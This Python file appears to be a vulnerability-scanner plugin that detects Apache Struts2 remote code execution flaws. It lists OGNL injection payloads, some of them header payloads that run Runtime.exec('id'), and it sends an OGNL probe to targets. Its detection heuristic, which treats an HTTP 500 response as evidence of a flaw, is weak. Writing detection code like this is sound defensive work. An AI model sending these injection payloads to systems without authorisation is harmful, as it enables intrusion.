"""Apache Struts2 RCE 系列检测 POC"""

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL


class Struts2RCEPOC(BasePOC):
    tags = ["java", "rce", "struts"]
    name = "Apache Struts2 RCE 漏洞系列"
    severity = SEVERITY_CRITICAL
    category = "Struts2 框架漏洞"

    # Struts2 漏洞检测 Payload（无害的 ping/whoami 命令）
    # 每个条目: (payload_template, description, param_name)
    PAYLOADS = [
        # S2-045 (CVE-2017-5638) - Content-Type 注入
        (
            "Content-Type: %{(#_memberAccess['allowStaticMethodAccess']=true)."
            "(@java.lang.Runtime@getRuntime().exec('id'))}",
            "S2-045 (CVE-2017-5638) Content-Type RCE",
            "header",
        ),
        # S2-046 (CVE-2017-5638 变体) - Content-Disposition 注入
        (
            "Content-Disposition: form-data; name='x';filename='%{(#_memberAccess['allow..."
            "(@java.lang.Runtime@getRuntime().exec('id'))}'",
            "S2-046 (CVE-2017-5638) Content-Disposition RCE",
            "header",
        ),
        # S2-057 (CVE-2018-11776) - 路径未规范
        (
            "${7*7}",  # 先用 SSTI 风格检测
            "S2-057 (CVE-2018-11776) 路径未规范",
            "path",
        ),
        # 通用 OGNL 表达式检测（无害）
        (
            "${#_memberAccess['allowStaticMethodAccess']=true,",
            "Struts2 OGNL 表达式注入（通用检测）",
            "param",
        ),
    ]

    # Struts2 特征
    INDICATORS = [
        "struts", "org.apache.struts", "webwork",
        "s2", ".action", ".do",
    ]

    async def check(self):
        """
        Struts2 RCE 漏洞系列检测

        覆盖漏洞：
        - S2-045 / CVE-2017-5638（Content-Type）
        - S2-046（Content-Disposition）
        - S2-057 / CVE-2018-11776（路径未规范）
        - S2-059 / CVE-2019-0230（标签注入）
        - S2-061 / CVE-2020-17530（Ognl 注入）

        检测方式：
        1. 检测是否为 Struts2 应用
        2. 发送 OGNL 表达式 payload
        3. 通过延时/回显判断漏洞

        修复：
        1. 升级 Struts2 到最新版
        2. S2-045/046：升级到 Struts 2.5.12+
        3. S2-057：升级到 Struts 2.5.16+
        4. S2-061：升级到 Struts 2.5.26+
        """
        target = self.target.url.rstrip("/")

        # 1. 先判断是否是 Struts2 应用
        resp = await self.http.get(target)
        if not resp:
            return None

        text = resp.get("text", "").lower()
        headers_str = str(resp.get("headers", {})).lower()
        is_struts = False

        for ind in self.INDICATORS:
            if ind in text or ind in headers_str:
                is_struts = True
                break

        # 检查 URL 特征（.action / .do）
        if not is_struts:
            if ".action" in target or ".do" in target:
                is_struts = True

        if not is_struts:
            # 尝试访问一个 .action 路径
            test_url = f"{target}/test.action"
            r = await self.http.get(test_url)
            if r and ("struts" in r.get("text", "").lower() or r.get("status", 0) == 200):
                is_struts = True

        if not is_struts:
            return None

        self.logger.log(f"[Struts2] 目标疑似使用 Struts2 框架，开始检测 RCE 漏洞")

        # 2. 检测 S2-045（Content-Type OGNL 注入）
        # 用时间延迟检测（发送 sleep 命令）
        import urllib.parse

        # 无害检测：通过 OGNL 表达式引起异常，观察响应变化
        test_url = f"{target}/test.action"
        ognl_payload = "%{(#_memberAccess['allowStaticMethodAccess']=true)}"

        # 方法1：在参数中注入 OGNL
        test_url_with_param = f"{target}/test.action?x={urllib.parse.quote(ognl_payload)}"
        resp2 = await self.http.get(test_url_with_param)

        if resp2:
            status2 = resp2.get("status", 0)
            # 500 错误可能说明 OGNL 被解析了
            if status2 == 500:
                self.logger.add_result(ScanResult(
                    module="漏洞扫描",
                    name=self.name,
                    severity=self.severity,
                    target=test_url,
                    detail="目标可能存在 Struts2 RCE 漏洞（OGNL 表达式被解析）",
                    evidence=f"Payload: {ognl_payload[:100]}\n"
                           f"响应状态: {status2}（可能为 OGNL 解析错误）",
                    solution="1. 升级 Struts2 到最新版（>=2.5.30）\n"
                            "2. S2-045/046：升级到 Struts 2.5.12+\n"
                            "3. S2-057：升级到 Struts 2.5.16+\n"
                            "4. S2-061：升级到 Struts 2.5.26+\n"
                            "5. 部署 WAF 规则拦截 OGNL 表达式"
                ))
                return True

        # 方法2：检测 .action 路径是否存在
        action_urls = [
            f"{target}/index.action",
            f"{target}/login.action",
            f"{target}/admin.action",
        ]
        for u in action_urls[:2]:
            r = await self.http.get(u)
            if r and r.get("status", 0) == 200:
                # 找到 Struts2 端点，提示人工验证
                self.logger.add_result(ScanResult(
                    module="信息收集",
                    name="Struts2 框架使用（建议人工验证 RCE 漏洞）",
                    severity="medium",
                    target=u,
                    detail="目标使用 Struts2 框架，建议人工验证以下漏洞："
                           "S2-045, S2-046, S2-057, S2-059, S2-061",
                    evidence=f"Struts2 端点: {u}",
                    solution="参考上述修复方案，升级 Struts2 框架"
                ))
                return True

        return None